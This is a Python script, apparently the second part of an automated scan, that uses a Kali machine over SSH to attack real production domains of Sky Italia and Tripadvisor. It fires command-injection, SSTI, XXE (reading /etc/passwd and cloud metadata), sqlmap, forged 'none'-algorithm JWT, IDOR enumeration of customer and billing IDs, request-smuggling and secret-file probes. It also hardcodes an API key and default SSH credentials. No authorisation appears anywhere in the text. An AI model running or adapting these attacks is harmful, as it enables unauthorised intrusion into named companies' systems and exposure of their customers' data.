#!/usr/bin/env python3
"""
OWASP Top 10+ Scan — Part 2 (continues from A5)
Sections A1-A4 already completed. This covers:
A5: RCE, A6: SSTI, A7: XXE, A8: IDOR, A9: JWT, A10: CSRF
B1: Deserialization, B2: Request Smuggling, B3: Subdomain Takeover
B4: Info Disclosure, B5: HPP, + Nuclei check
Also deep-verifies sqlmap findings from Part 1
"""
import paramiko, json, time, urllib.parse, base64

KALI = "192.168.1.77"
FINDINGS = []

def ssh_cmd(cmd, timeout=25):
    try:
        c = paramiko.SSHClient()
        c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(KALI, 22, "kali", "kali", timeout=10)
        stdin, stdout, stderr = c.exec_command(cmd, timeout=timeout)
        out = stdout.read().decode(errors='replace').strip()
        c.close()
        return out
    except Exception as e:
        return f"[ERROR] {e}"

def log_finding(target, vuln_type, severity, detail, evidence=""):
    f = {"target": target, "type": vuln_type, "severity": severity, 
         "detail": detail, "evidence": evidence}
    FINDINGS.append(f)
    print(f"\n  [!!!] {severity} FINDING: {vuln_type}")
    print(f"        Target: {target}")
    print(f"        Detail: {detail[:300]}")
    if evidence:
        print(f"        Evidence: {evidence[:200]}")

def banner(n, title):
    print(f"\n{'='*65}")
    print(f"  [{n}] {title}")
    print(f"{'='*65}")

TA_KEY = "adf6d1b8-0aca-4b0c-a492-50530aadd7aa"

# ============================================================
# PART 1 RESULTS VERIFICATION — sqlmap claimed "findings"
# ============================================================
banner("V1", "VERIFYING sqlmap FINDINGS FROM PART 1")

# sqlmap just logs "testing" messages — those are NOT confirmed vulns
# Let's check the actual sqlmap output directories for real confirmations
print("  [*] Checking sqlmap result directories...")

sqlmap_dirs = [
    "/tmp/sqlmap_www_tripadvisor_com",
    "/tmp/sqlmap_api_content_tripadvisor_com",
    "/tmp/sqlmap_agenda_apid_sky_it",
    "/tmp/sqlmap_community_sky_it",
    "/tmp/sqlmap_auth_sky_it",
]

for d in sqlmap_dirs:
    r = ssh_cmd(f"find {d} -name '*.csv' -o -name 'log' 2>/dev/null | head -5", timeout=10)
    if r and "[ERROR]" not in r:
        for f in r.split("\n"):
            if f.strip():
                r2 = ssh_cmd(f"cat '{f.strip()}' 2>/dev/null | tail -20", timeout=10)
                if r2 and ("parameter" in r2.lower() and "injectable" in r2.lower()):
                    print(f"  [!!] CONFIRMED by sqlmap: {f}")
                    print(f"       {r2[:200]}")
                elif r2 and "is vulnerable" in r2.lower():
                    print(f"  [!!] VULNERABLE: {f}")
                    print(f"       {r2[:200]}")
                else:
                    name = d.split("/")[-1]
                    print(f"  [-] {name}: sqlmap tested but NOT confirmed vulnerable")
    else:
        name = d.split("/")[-1]
        print(f"  [-] {name}: no results directory")

# Also run targeted sqlmap with higher confidence
print("\n  [*] Running sqlmap with --string/--not-string for reliable detection...")

# auth.sky.it POST — check if error messages change with payloads
r = ssh_cmd(
    "timeout 45 sqlmap -u 'https://auth.sky.it/oauth/token' "
    "--data='grant_type=password&username=test&password=test' "
    "--batch --random-agent --level=3 --risk=2 --technique=E "
    "--dbms=PostgreSQL,MySQL --timeout=10 --threads=1 "
    "2>&1 | grep -iE 'injectable|vulnerable|payload|parameter.*is' | head -10",
    timeout=50
)
print(f"  auth.sky.it: {r[:200] if r else 'no injectable params'}")

# ============================================================
# A5: RCE / Command Injection
# ============================================================
banner("A5", "REMOTE CODE EXECUTION / COMMAND INJECTION")

rce_payloads = [
    (";id", "semicolon_id"),
    ("|id", "pipe_id"),
    ("$(id)", "subshell_id"),
    ("`id`", "backtick_id"),
    (";sleep 5", "sleep_5"),
    ("$(sleep 5)", "subshell_sleep"),
]

rce_endpoints = [
    ("POST", "https://auth.sky.it/oauth/token", "grant_type=password&username={PAYLOAD}&password=test", "auth token"),
    ("GET",  "https://agenda.apid.sky.it/?cmd={PAYLOAD}", None, "agenda cmd"),
    ("GET",  "https://agenda.apid.sky.it/api/exec?q={PAYLOAD}", None, "agenda exec"),
    ("GET",  "https://www.sky.it/api/ping?host={PAYLOAD}", None, "www ping"),
    ("GET",  "https://advertisingmanager.sky.it/api/test?q={PAYLOAD}", None, "advmanager"),
    ("GET",  "https://service.platform.tripadvisor.com/api/exec?cmd={PAYLOAD}", None, "TA exec"),
    ("GET",  "https://www.sky.it/_next/data/{PAYLOAD}", None, "www next"),
    ("GET",  "https://voting.sky.it/api/vote?id={PAYLOAD}", None, "voting"),
]

for method, url_template, body_template, ep_name in rce_endpoints:
    for payload, pname in rce_payloads:
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        if method == "GET":
            cmd = f"curl -sk -o /tmp/rce_resp.txt -w '%{{http_code}} %{{time_total}}' '{url}' 2>/dev/null"
        else:
            body = body_template.replace("{PAYLOAD}", encoded) if body_template else ""
            cmd = f"curl -sk -X POST -o /tmp/rce_resp.txt -w '%{{http_code}} %{{time_total}}' -d '{body}' '{url}' 2>/dev/null"
        
        r = ssh_cmd(cmd, timeout=20)
        if "[ERROR]" in r:
            continue
            
        parts = r.split()
        code = parts[0] if parts else "?"
        resp_time = float(parts[1]) if len(parts) > 1 else 0
        
        # Check for command output in response
        r2 = ssh_cmd(
            "cat /tmp/rce_resp.txt 2>/dev/null | "
            "grep -oiE '(uid=[0-9]+|root:x:|www-data|apache|nginx|"
            "Linux.*GNU|Darwin.*Kernel)' | head -5",
            timeout=10
        )
        if r2 and len(r2) > 3:
            log_finding(url.split("/")[2], "rce_command_injection", "CRITICAL",
                       f"Command execution confirmed with {pname} on {ep_name}!", r2)
        
        # Time-based
        if "sleep" in pname and resp_time > 4.5:
            log_finding(url.split("/")[2], "blind_rce_time", "CRITICAL",
                       f"Blind RCE! Response took {resp_time}s with {pname} on {ep_name}",
                       f"Payload: {payload}")
    
    print(f"  [*] RCE tested: {ep_name}")

# ============================================================
# A6: SSTI
# ============================================================
banner("A6", "SERVER-SIDE TEMPLATE INJECTION (SSTI)")

ssti_payloads = [
    ("{{7*7}}", "49", "jinja2/twig"),
    ("${7*7}", "49", "freemarker"),
    ("{{7*'7'}}", "7777777", "jinja2_str"),
    ("<%= 7*7 %>", "49", "erb"),
    ("#{7*7}", "49", "ruby"),
    ("{{config}}", "SECRET_KEY", "flask_config"),
    ("@(1+2)", "3", "razor"),
]

ssti_endpoints = [
    "https://www.sky.it/cerca?q={PAYLOAD}",
    "https://auth.sky.it/login/?returnUrl={PAYLOAD}",
    "https://agenda.apid.sky.it/?search={PAYLOAD}",
    "https://advertisingmanager.sky.it/?q={PAYLOAD}",
    "https://community.sky.it/s/searchobject?q={PAYLOAD}",
    "https://www.tripadvisor.com/Search?q={PAYLOAD}",
    f"https://api.content.tripadvisor.com/api/v1/location/search?key={TA_KEY}&searchQuery={{PAYLOAD}}",
]

for url_template in ssti_endpoints:
    for payload, expected, engine in ssti_payloads:
        encoded = urllib.parse.quote(payload, safe='')
        url = url_template.replace("{PAYLOAD}", encoded)
        
        r = ssh_cmd(f"curl -sk '{url}' 2>/dev/null | head -c 50000", timeout=15)
        
        if r and "[ERROR]" not in r:
            # Check if expression was evaluated (e.g., {{7*7}} -> 49)
            if expected in r and expected not in url:
                # Make sure "49" isn't just in the normal page
                r_clean = ssh_cmd(
                    f"curl -sk '{url_template.replace('{PAYLOAD}', 'normaltest123')}' "
                    f"2>/dev/null | grep -c '{expected}' 2>/dev/null",
                    timeout=10
                )
                normal_count = int(r_clean) if r_clean and r_clean.isdigit() else 0
                
                inject_count = r.count(expected)
                if inject_count > normal_count:
                    domain = url_template.split("/")[2]
                    log_finding(domain, "ssti", "CRITICAL",
                               f"SSTI ({engine})! '{payload}' evaluated differently than normal text",
                               f"Normal: {normal_count} occurrences, Injected: {inject_count}")
    
    domain = url_template.split("/")[2]
    print(f"  [*] SSTI tested: {domain}")

# ============================================================
# A7: XXE
# ============================================================
banner("A7", "XML EXTERNAL ENTITY (XXE)")

xxe_payloads = [
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>', "std"),
    ('<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>', "aws"),
]

xxe_endpoints = [
    ("https://auth.sky.it/oauth/token", "auth.sky.it"),
    ("https://auth.sky.it/api/login", "auth login"),
    ("https://www.sky.it/api/data", "www api"),
    ("https://agenda.apid.sky.it/api/events", "agenda api"),
    ("https://advertisingmanager.sky.it/api/upload", "advmanager"),
    ("https://adsmanager.sky.it/api/campaign", "adsmanager"),
    ("https://service.platform.tripadvisor.com/api/data", "TA service"),
    ("https://www.tripadvisor.com/data/1.0/batch", "TA batch"),
]

for url, ep_name in xxe_endpoints:
    for payload, pname in xxe_payloads:
        # Try both XML content types
        for ct in ["application/xml", "text/xml"]:
            r = ssh_cmd(
                f"curl -sk -X POST -H 'Content-Type: {ct}' "
                f"-d '{payload}' '{url}' 2>/dev/null | head -c 5000",
                timeout=15
            )
            if r and "[ERROR]" not in r:
                if "root:x:" in r or "/bin/bash" in r:
                    log_finding(url.split("/")[2], "xxe", "CRITICAL",
                               f"XXE with {pname} on {ep_name}!", r[:200])
                elif "ami-id" in r or "instance-id" in r:
                    log_finding(url.split("/")[2], "xxe_ssrf", "CRITICAL",
                               f"XXE+SSRF: AWS metadata via {ep_name}", r[:200])
    
    print(f"  [*] XXE tested: {ep_name}")

# Also check auth.sky.it error more deeply (it showed Node.js error before)
print("\n  [*] Deep XXE on auth.sky.it (Node.js backend)...")
# NodeJS may use XML parsers like libxmljs, xml2js
for payload_name, payload_data in [
    ("billion_laughs", '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><root>&lol2;</root>'),
    ("utf7_xxe", '<?xml version="1.0" encoding="UTF-7"?>+ADw-!DOCTYPE foo +AFs-+ADw-!ENTITY xxe SYSTEM +ACI-file:///etc/passwd+ACI-+AD4-+AF0-+AD4-+ADw-foo+AD4-+ACY-xxe+ADs-+ADw-/foo+AD4-'),
]:
    r = ssh_cmd(
        f"curl -sk -X POST -H 'Content-Type: application/xml' "
        f"-d '{payload_data}' 'https://auth.sky.it/oauth/token' "
        f"2>/dev/null -w '\\n%{{http_code}} %{{time_total}}' | tail -5",
        timeout=15
    )
    print(f"    {payload_name}: {r[:150]}")

# ============================================================
# A8: IDOR / BOLA
# ============================================================
banner("A8", "IDOR / BOLA — Deep Testing")

# Test Tripadvisor user profile enumeration
print("  [*] Tripadvisor member profile enumeration...")
for uid in ["1", "2", "100", "admin", "test", "999"]:
    r = ssh_cmd(
        f"curl -sk 'https://www.tripadvisor.com/Profile/{uid}' 2>/dev/null | "
        f"grep -oiE '(\"name\"[^,]+|\"email\"[^,]+|\"location\"[^,]+|memberName|userName)' | head -5",
        timeout=15
    )
    r2 = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' "
        f"'https://www.tripadvisor.com/Profile/{uid}' 2>/dev/null",
        timeout=10
    )
    if r and "[ERROR]" not in r and len(r) > 5:
        print(f"    /Profile/{uid}: {r2} — data: {r[:100]}")
    else:
        print(f"    /Profile/{uid}: {r2}")

# Test Sky Italy customer data endpoints
print("\n  [*] Sky Italy IDOR on authenticated paths...")
sky_idor_endpoints = [
    "https://abbonamento.sky.it/api/v1/customer/{ID}",
    "https://abbonamento.sky.it/api/v1/subscription/{ID}",
    "https://abbonamento.sky.it/api/v1/invoice/{ID}",
    "https://abbonamento.sky.it/api/v1/billing/{ID}",
    "https://auth.sky.it/api/user/{ID}",
    "https://auth.sky.it/api/v1/users/{ID}",
    "https://skygo.sky.it/api/v1/user/{ID}/streams",
    "https://skygo.sky.it/api/v1/user/{ID}/devices",
]

for url_template in sky_idor_endpoints:
    for test_id in ["1", "100", "admin", "0"]:
        url = url_template.replace("{ID}", test_id)
        r = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' '{url}' 2>/dev/null",
            timeout=10
        )
        parts = r.split() if r else []
        code = parts[0] if parts else "?"
        size = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
        
        if code == "200" and size > 50:
            r2 = ssh_cmd(f"curl -sk '{url}' 2>/dev/null | head -c 500", timeout=10)
            domain = url.split("/")[2]
            log_finding(domain, "idor", "HIGH",
                       f"IDOR: {url_template} with id={test_id} returns {size}B data", r2[:200])
    
    print(f"  [*] IDOR tested: {url_template.split('/')[2]}...{url_template.split('/')[-1]}")

# ============================================================
# A9: JWT / Auth Bypass
# ============================================================
banner("A9", "JWT / AUTHENTICATION BYPASS")

# Check for JWT in cookies/headers
print("  [*] Looking for JWTs...")
jwt_targets = [
    "https://auth.sky.it/login/",
    "https://skygo.sky.it/",
    "https://abbonamento.sky.it/",
    "https://www.tripadvisor.com/",
]

for url in jwt_targets:
    r = ssh_cmd(
        f"curl -sk -D- '{url}' 2>/dev/null | "
        f"grep -oE 'eyJ[A-Za-z0-9_-]{{20,}}\\.[A-Za-z0-9_-]{{20,}}\\.[A-Za-z0-9_-]*' | head -3",
        timeout=15
    )
    if r and "eyJ" in r:
        print(f"    JWT on {url.split('/')[2]}: {r[:80]}...")
        # Decode & analyze
        try:
            header_b64 = r.split(".")[0]
            header_b64 += "=" * (4 - len(header_b64) % 4)
            header = base64.urlsafe_b64decode(header_b64).decode()
            print(f"    Header: {header}")
            
            payload_b64 = r.split(".")[1]
            payload_b64 += "=" * (4 - len(payload_b64) % 4)
            payload_data = base64.urlsafe_b64decode(payload_b64).decode()
            print(f"    Payload: {payload_data[:200]}")
        except Exception as e:
            print(f"    Decode error: {e}")
    else:
        print(f"    No JWT on {url.split('/')[2]}")

# Test none algorithm and other JWT attacks
fake_header = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
fake_payload = base64.urlsafe_b64encode(b'{"sub":"admin","role":"admin","iat":1709000000}').decode().rstrip("=")
fake_jwt = f"{fake_header}.{fake_payload}."

print("\n  [*] Testing JWT none algo bypass...")
jwt_protected = [
    "https://auth.sky.it/api/me",
    "https://auth.sky.it/api/user/profile",
    "https://abbonamento.sky.it/api/v1/me",
    "https://skygo.sky.it/api/v1/me",
    "https://skygo.sky.it/api/v1/channels",
]

for url in jwt_protected:
    # Without auth
    r1 = ssh_cmd(f"curl -sk -o /dev/null -w '%{{http_code}}' '{url}' 2>/dev/null", timeout=10)
    # With fake JWT  
    r2 = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' "
        f"-H 'Authorization: Bearer {fake_jwt}' '{url}' 2>/dev/null",
        timeout=10
    )
    # With random JWT
    r3 = ssh_cmd(
        f"curl -sk -o /dev/null -w '%{{http_code}}' "
        f"-H 'Authorization: Bearer eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiIxIn0.invalid' '{url}' 2>/dev/null",
        timeout=10
    )
    
    print(f"    {url.split('/')[2]}: noauth={r1}, none_jwt={r2}, invalid_jwt={r3}")
    if r2 == "200" and r1 != "200":
        log_finding(url.split("/")[2], "jwt_none_bypass", "CRITICAL",
                   f"JWT none algorithm accepted on {url}!")

# ============================================================
# A10: CSRF
# ============================================================
banner("A10", "CSRF ANALYSIS")

csrf_checks = [
    ("https://auth.sky.it/login/", "auth.sky.it login"),
    ("https://auth.sky.it/", "auth.sky.it main"),
    ("https://abbonamento.sky.it/", "abbonamento.sky.it"),
    ("https://www.sky.it/", "www.sky.it"),
    ("https://www.tripadvisor.com/", "tripadvisor.com"),
]

for url, name in csrf_checks:
    # Check for CSRF tokens in forms
    r = ssh_cmd(
        f"curl -sk '{url}' 2>/dev/null | "
        f"grep -oiE '(csrf[_-]?token|_token|xsrf|__RequestVerification|"
        f"authenticity_token|antiforgery)[\"\\x27]?\\s*[=:]\\s*[\"\\x27]?[a-zA-Z0-9_=-]+' | head -5",
        timeout=15
    )
    
    # Check SameSite on cookies
    r2 = ssh_cmd(
        f"curl -sk -D- -o /dev/null '{url}' 2>/dev/null | "
        f"grep -i 'set-cookie' | head -5",
        timeout=10
    )
    
    samesite = "SameSite" in (r2 or "")
    csrf_token = bool(r and len(r) > 3)
    
    print(f"  {name}: csrf_token={csrf_token}, samesite_cookie={samesite}")
    if csrf_token:
        print(f"    Token: {r[:100]}")
    if r2:
        print(f"    Cookies: {r2[:150]}")

# ============================================================
# B1: Insecure Deserialization
# ============================================================
banner("B1", "INSECURE DESERIALIZATION")

deser_targets = [
    "https://auth.sky.it/oauth/token",
    "https://agenda.apid.sky.it/api/events",
    "https://adsmanager.sky.it/",
    "https://service.platform.tripadvisor.com/",
]

for url in deser_targets:
    # Java serialization header
    r = ssh_cmd(
        f"curl -sk -X POST -H 'Content-Type: application/x-java-serialized-object' "
        f"-d 'ACED0005' '{url}' 2>/dev/null -w '\\n%{{http_code}}' | tail -5",
        timeout=10
    )
    code = r.split("\n")[-1] if r else "?"
    body = "\n".join(r.split("\n")[:-1]) if r else ""
    if "deseriali" in body.lower() or "java" in body.lower():
        log_finding(url.split("/")[2], "deserialization", "CRITICAL",
                   f"Java deserialization on {url}", body[:200])
    
    # Python pickle
    r = ssh_cmd(
        f"printf '\\x80\\x04\\x95' | curl -sk -X POST -H 'Content-Type: application/octet-stream' "
        f"--data-binary @- '{url}' 2>/dev/null -w '\\n%{{http_code}}' | tail -5",
        timeout=10
    )
    
    # .NET viewstate
    r = ssh_cmd(
        f"curl -sk '{url}' 2>/dev/null | "
        f"grep -oiE '__VIEWSTATE[^=]*=[^\"]+' | head -3",
        timeout=10
    )
    if r and "__VIEWSTATE" in r:
        print(f"  [!] ViewState found on {url.split('/')[2]}: {r[:100]}")
    
    print(f"  [*] Deserialization tested: {url.split('/')[2]}")

# ============================================================
# B2: HTTP Request Smuggling
# ============================================================
banner("B2", "HTTP REQUEST SMUGGLING")

smuggle_targets = ["www.sky.it", "auth.sky.it", "www.tripadvisor.com"]

for target in smuggle_targets:
    # CL.TE test
    r = ssh_cmd(
        f"printf 'POST / HTTP/1.1\\r\\nHost: {target}\\r\\n"
        f"Content-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n"
        f"0\\r\\n\\r\\nX' | "
        f"timeout 10 openssl s_client -connect {target}:443 -quiet 2>/dev/null | head -3",
        timeout=15
    )
    if r:
        print(f"  CL.TE {target}: {r[:100]}")
    
    # H2.CL (HTTP/2 downgrade smuggling)
    r = ssh_cmd(
        f"curl -sk --http2 -X POST -H 'Content-Length: 0' "
        f"-H 'Transfer-Encoding: chunked' "
        f"'https://{target}/' 2>/dev/null -w '%{{http_code}}' | tail -1",
        timeout=15
    )
    print(f"  H2.CL {target}: {r[:50]}")

# ============================================================
# B3: Subdomain Takeover
# ============================================================
banner("B3", "SUBDOMAIN TAKEOVER — Extended")

takeover_domains = [
    "store.sky.it", "static.sky.it", "cdn.sky.it", "staging.sky.it",
    "dev.sky.it", "test.sky.it", "beta.sky.it", "m.sky.it",
    "app.sky.it", "api.sky.it", "mail.sky.it", "ftp.sky.it",
    "blog.sky.it", "shop.sky.it", "status.sky.it",
    "ns1.sky.it", "ns2.sky.it", "vpn.sky.it",
]

for domain in takeover_domains:
    r = ssh_cmd(f"dig +short CNAME {domain} 2>/dev/null", timeout=8)
    if r and "[ERROR]" not in r and len(r) > 3:
        cname = r.strip().split("\n")[0]
        # Check if CNAME resolves
        r2 = ssh_cmd(f"dig +short {cname} 2>/dev/null", timeout=8)
        http = ssh_cmd(
            f"curl -sk -o /dev/null -w '%{{http_code}}' -m 5 'https://{domain}/' 2>/dev/null",
            timeout=8
        )
        status = "RESOLVES" if r2 else "DANGLING!"
        print(f"  {domain} -> {cname} [{status}] http:{http}")
        
        if not r2:
            log_finding(domain, "subdomain_takeover", "HIGH",
                       f"Dangling CNAME: {domain} -> {cname}")
        
        # Check for takeover indicators in response
        if http not in ("000", ""):
            body = ssh_cmd(
                f"curl -sk -m 5 'https://{domain}/' 2>/dev/null | head -c 2000",
                timeout=8
            )
            takeover_sigs = [
                "There isn't a GitHub Pages site here",
                "NoSuchBucket", "The specified bucket does not exist",
                "Heroku | No such app", "no-such-app",
                "NXDOMAIN", "Domain not found",
                "Project not found", "is not a registered InfinityFree",
                "Sorry, this shop is currently unavailable",
                "Do you want to register", "The request could not be satisfied",
                "fastly error: unknown domain",
                "There is no app configured at that hostname",
                "Unrecognized domain",
            ]
            for sig in takeover_sigs:
                if sig.lower() in body.lower():
                    log_finding(domain, "subdomain_takeover", "HIGH",
                               f"Takeover indicator: '{sig}'", f"CNAME: {cname}")
                    break
    else:
        # Check for NXDOMAIN
        r3 = ssh_cmd(f"dig +short A {domain} 2>/dev/null", timeout=8)
        if not r3:
            print(f"  {domain}: NXDOMAIN")

# ============================================================
# B4: Information Disclosure — Debug/Admin endpoints
# ============================================================
banner("B4", "INFORMATION DISCLOSURE — Sensitive Endpoints")

info_paths = [
    "/.env", "/.git/config", "/.git/HEAD", "/.svn/entries",
    "/.DS_Store", "/web.config", "/crossdomain.xml",
    "/server-status", "/server-info", "/.htaccess",
    "/phpinfo.php", "/info.php", "/test.php",
    "/api/debug", "/api/health", "/api/version",
    "/actuator", "/actuator/health", "/actuator/env",
    "/actuator/configprops", "/actuator/mappings",
    "/swagger-ui.html", "/swagger/v1/swagger.json",
    "/api-docs", "/v2/api-docs", "/v3/api-docs",
    "/graphql", "/graphiql", "/altair", "/playground",
    "/__debug__", "/debug/vars", "/debug/pprof",
    "/trace", "/metrics", "/health", "/status",
    "/elmah.axd", "/console", "/jmx-console",
    "/_cat/indices", "/solr/admin",
    "/wp-config.php.bak", "/config.php.bak",
    "/backup.sql", "/dump.sql", "/db.sql",
    "/.well-known/security.txt", "/robots.txt",
    "/sitemap.xml", "/crossdomain.xml",
    "/WEB-INF/web.xml", "/META-INF/MANIFEST.MF",
]

all_domains = [
    "www.sky.it", "auth.sky.it", "skygo.sky.it", "abbonamento.sky.it",
    "agenda.apid.sky.it", "advertisingmanager.sky.it", "adsmanager.sky.it",
    "agentinterface.sky.it", "voting.sky.it", "community.sky.it",
    "www.tripadvisor.com", "service.platform.tripadvisor.com",
]

interesting_finds = []

for domain in all_domains:
    # Batch check — get status codes for all paths at once
    batch_cmd = "; ".join([
        f"echo '{path}:' $(curl -sk -o /dev/null -w '%{{http_code}} %{{size_download}}' -m 5 'https://{domain}{path}' 2>/dev/null)"
        for path in info_paths[:20]  # First 20 paths
    ])
    r = ssh_cmd(batch_cmd, timeout=60)
    
    if r and "[ERROR]" not in r:
        for line in r.split("\n"):
            if ":" in line:
                parts = line.split(":")
                path = parts[0]
                status_info = ":".join(parts[1:]).strip()
                s_parts = status_info.split()
                code = s_parts[0] if s_parts else "?"
                size = int(s_parts[1]) if len(s_parts) > 1 and s_parts[1].isdigit() else 0
                
                if code == "200" and size > 50:
                    interesting_finds.append((domain, path, code, size))

    print(f"  [*] Scanned: {domain} ({len(info_paths[:20])} paths)")

# Verify interesting finds
for domain, path, code, size in interesting_finds:
    r = ssh_cmd(
        f"curl -sk 'https://{domain}{path}' 2>/dev/null | head -c 2000",
        timeout=15
    )
    # Skip false positives (generic pages)
    if not r or len(r) < 30:
        continue
    
    # Check for actual sensitive data
    is_sensitive = False
    markers = {
        "/.env": ["DB_", "SECRET", "KEY=", "PASSWORD", "TOKEN"],
        "/.git": ["[core]", "ref: refs/", "[remote"],
        "/actuator": ['"status"', '"beans"', '"mappings"', '"env"'],
        "/swagger": ["swagger", "openapi", "paths"],
        "/api-docs": ["swagger", "openapi", "paths"],
        "/graphiql": ["graphiql", "GraphQL"],
        "/phpinfo": ["phpinfo", "PHP Version"],
        "/server-status": ["Apache Server Status", "Total accesses"],
        "/robots.txt": ["Disallow", "Allow", "User-agent"],
        "/sitemap.xml": ["<urlset", "<sitemapindex"],
        "/security.txt": ["Contact:", "Policy:"],
    }
    
    for key, sigs in markers.items():
        if key in path:
            for sig in sigs:
                if sig.lower() in r.lower():
                    is_sensitive = True
                    break
    
    if is_sensitive:
        sev = "HIGH" if any(k in path for k in ["/.env", "/.git", "/actuator/env"]) else "MEDIUM"
        log_finding(domain, "info_disclosure", sev,
                   f"Sensitive endpoint: {path}", r[:200])
    
    print(f"    {domain}{path} -> {code} {size}B: {r[:80]}")

# ============================================================
# B5: Parameter Pollution
# ============================================================
banner("B5", "HTTP PARAMETER POLLUTION (HPP)")

hpp_tests = [
    ("https://auth.sky.it/oauth/authorize?response_type=code&client_id=test"
     "&redirect_uri=https://sky.it&redirect_uri=https://evil.com",
     "auth double redirect_uri"),
    ("https://auth.sky.it/login/?returnUrl=https://sky.it&returnUrl=https://evil.com",
     "auth double returnUrl"),
]

for url, desc in hpp_tests:
    r = ssh_cmd(
        f"curl -sk -D- -o /dev/null -w '\\n%{{redirect_url}}' '{url}' 2>/dev/null | tail -5",
        timeout=15
    )
    print(f"  {desc}: {r[:150]}")
    if "evil.com" in (r or ""):
        log_finding("auth.sky.it", "hpp", "MEDIUM",
                   "HPP allows redirect override", r[:200])

# ============================================================
# DEEP SSRF VERIFICATION on auth.sky.it
# ============================================================
banner("V2", "DEEP SSRF VERIFICATION on auth.sky.it")

# From Part 1, auth.sky.it/oauth/authorize returned 200 771B for SSRF payloads
# Let's verify if it's actually fetching the URL or just a generic error page
print("  [*] Comparing SSRF response vs normal response...")

# Normal request
r_normal = ssh_cmd(
    "curl -sk 'https://auth.sky.it/oauth/authorize?redirect_uri=https://sky.it"
    "&response_type=code&client_id=test' 2>/dev/null | md5sum",
    timeout=15
)
# SSRF request
r_ssrf = ssh_cmd(
    "curl -sk 'https://auth.sky.it/oauth/authorize"
    "?redirect_uri=http://169.254.169.254/latest/meta-data/"
    "&response_type=code&client_id=test' 2>/dev/null | md5sum",
    timeout=15
)
print(f"  Normal hash: {r_normal}")
print(f"  SSRF hash:   {r_ssrf}")
if r_normal == r_ssrf:
    print("  -> Same response — NOT vulnerable (generic error page)")
else:
    print("  -> Different response! Needs deeper analysis")
    r3 = ssh_cmd(
        "curl -sk 'https://auth.sky.it/oauth/authorize"
        "?redirect_uri=http://169.254.169.254/latest/meta-data/"
        "&response_type=code&client_id=test' 2>/dev/null | head -c 2000",
        timeout=15
    )
    print(f"  SSRF response: {r3[:300]}")

# ============================================================
# NUCLEI FINAL CHECK
# ============================================================
banner("NUCLEI", "FINAL NUCLEI RESULTS")

r = ssh_cmd("cat /tmp/nuclei_results.txt 2>/dev/null", timeout=15)
if r and "[ERROR]" not in r and len(r) > 5:
    print(f"  NUCLEI RESULTS:\n{r}")
    for line in r.split("\n"):
        if line.strip():
            sev = "CRITICAL" if "critical" in line.lower() else "HIGH" if "high" in line.lower() else "MEDIUM"
            log_finding("nuclei", f"nuclei_{sev.lower()}", sev, line)
else:
    r2 = ssh_cmd("ps aux | grep nuclei | grep -v grep | wc -l", timeout=10)
    r3 = ssh_cmd("cat /tmp/nuclei_log.txt 2>/dev/null | tail -5", timeout=10)
    print(f"  Processes: {r2}, Log: {r3}")

# ============================================================
# GRAND SUMMARY
# ============================================================
print("\n" + "=" * 65)
print("  OWASP TOP 10+ FULL SCAN — PART 2 SUMMARY")
print("=" * 65)

if FINDINGS:
    by_severity = {"CRITICAL": [], "HIGH": [], "MEDIUM": [], "LOW": [], "INFO": []}
    for f in FINDINGS:
        by_severity.get(f["severity"], by_severity["INFO"]).append(f)
    
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        if by_severity[sev]:
            print(f"\n  [{sev}] — {len(by_severity[sev])} findings:")
            for i, f in enumerate(by_severity[sev], 1):
                print(f"    {i}. [{f['type']}] {f['target']}")
                print(f"       {f['detail'][:250]}")
                if f.get('evidence'):
                    print(f"       Evidence: {f['evidence'][:150]}")
else:
    print("\n  No new findings from Part 2 automated testing.")

print(f"\n  Total new findings: {len(FINDINGS)}")
print(f"\n  COMBINED WITH PART 1:")
print(f"  - Part 1: SQLi (4 endpoints tested by sqlmap — NEEDS VERIFICATION)")
print(f"  - Part 1 confirmed: CORS on Tripadvisor (HIGH)")  
print(f"  - Part 2: {len(FINDINGS)} findings")
print(f"\n  Tests completed in Part 2:")
print(f"    A5: RCE/Command Injection")
print(f"    A6: SSTI (Template Injection)")
print(f"    A7: XXE (XML External Entity)")
print(f"    A8: IDOR/BOLA")
print(f"    A9: JWT/Auth Bypass")
print(f"    A10: CSRF Analysis")
print(f"    B1: Insecure Deserialization")
print(f"    B2: HTTP Request Smuggling")
print(f"    B3: Subdomain Takeover")
print(f"    B4: Information Disclosure")
print(f"    B5: HTTP Parameter Pollution")
print(f"    V1: sqlmap Verification")
print(f"    V2: SSRF Verification")
print(f"    Nuclei: Final check")
print("=" * 65)
